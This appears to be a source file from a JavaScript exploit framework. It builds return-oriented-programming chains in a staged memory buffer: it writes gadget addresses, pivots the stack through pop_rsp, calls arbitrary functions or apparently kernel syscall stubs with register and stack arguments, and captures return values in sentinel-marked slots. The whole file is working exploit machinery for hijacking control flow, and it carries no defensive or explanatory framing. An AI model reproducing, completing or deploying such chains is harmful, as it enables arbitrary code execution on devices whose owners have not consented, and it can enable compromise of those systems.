//#region Constants
const ROP_H = 0x4000;
const ROP_LIMIT = ROP_H + 0x7000;
const PIVOT_BUF = 0x380;
const PIVOT_BUF_ARG = 0x388;
const CHAIN_SENTINEL_LO = 0xdeadbeef;
const CHAIN_SENTINEL_HI = 0xdeadbeef;
//#endregion

//#region Chain
function mount_pivot(stage, targets, c1, cursor) {
  if (ROP_H + cursor > ROP_LIMIT) throw new Error('ROP_TOO_LONG|' + cursor);

  stage_write64(stage_view, PIVOT_BUF, targets.pop_rsp);
  stage_write64(stage_view, PIVOT_BUF_ARG, stage.backing + ROP_H);
  stage_write64(stage_view, STAGE_K + 8, stage.backing + PIVOT_BUF);
  stage_write64(stage_view, STAGE_K + 16, targets.pivot_target);
}

function build_call_sequence(stage, targets, calls, c1, results) {
  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };
  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];

  for (let index = 0; index < calls.length; index++) {
    const call = calls[index];
    // Raw entries emit an explicit gadget/qword sequence and bypass the fixed
    // argument pops and the result store. Used for data-dependent calls such
    // as close(*(u32*)&buffer), where the fd only exists at run time.
    if (call.raw) {
      for (const word of call.raw) emit(to_bigint(word));
      continue;
    }
    emit_pair(targets.pop_rax, to_bigint(call.rax === undefined ? 0 : call.rax));
    for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(call.args && call.args[i] !== undefined ? call.args[i] : 0));
    emit(to_bigint(call.address));
    const stackArgs = Array.isArray(call.stack_args) ? call.stack_args : [];
    if (stackArgs.length) {
      // SysV: on entry [rsp] is the return address and args 7+ start at
      // [rsp+8]. The libkernel stubs are leaves, so the kernel reads arg7
      // from [rsp+8] at `syscall`.
      //   [rsp+0]  pop_rdi   <- stub returns here
      //   [rsp+8]  arg7      <- popped into rdi (rax preserved)
      //   [rsp+16] pop_rdi   <- bridge; pops a dummy, then returns to the
      //                         store sequence (or the next call)
      //   [rsp+24] dummy
      // `resume` here must be a code gadget, never a stack address: `ret`
      // treats it as the next RIP.
      if (stackArgs.length !== 1) throw new Error('STACK_ARGS_UNSUPPORTED');
      emit(targets.pop_rdi);
      emit(to_bigint(stackArgs[0]));
      emit(targets.pop_rdi);
      emit(0);
    }
    if (results) {
      emit_pair(targets.pop_rdi, stage.backing + results + index * 8);
      emit(targets.store_rax);
    }
  }

  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}

function build_call_chain(stage, targets, address, args, c1, slot, rax, restore = 0) {
  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };

  emit_pair(targets.pop_rax, to_bigint(rax ?? 0));

  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];
  for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(args[i] ?? 0));

  emit(to_bigint(address));
  emit_pair(targets.pop_rdi, stage.backing + slot);
  emit(targets.store_rax);
  if (restore) {
    emit_pair(targets.pop_rax, to_bigint(restore.value));
    emit_pair(targets.pop_rdi, to_bigint(restore.slot));
    emit(targets.store_rax);
  }
  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}
//#endregion

//#region Result slot
function seed_result(offset) {
  stage_write32(stage_view, offset, CHAIN_SENTINEL_LO);
  stage_write32(stage_view, offset + 4, CHAIN_SENTINEL_HI);
}

function result_is_seeded(offset) {
  return stage_view.getUint32(offset, true) === CHAIN_SENTINEL_LO && stage_view.getUint32(offset + 4, true) === CHAIN_SENTINEL_HI;
}
//#endregion
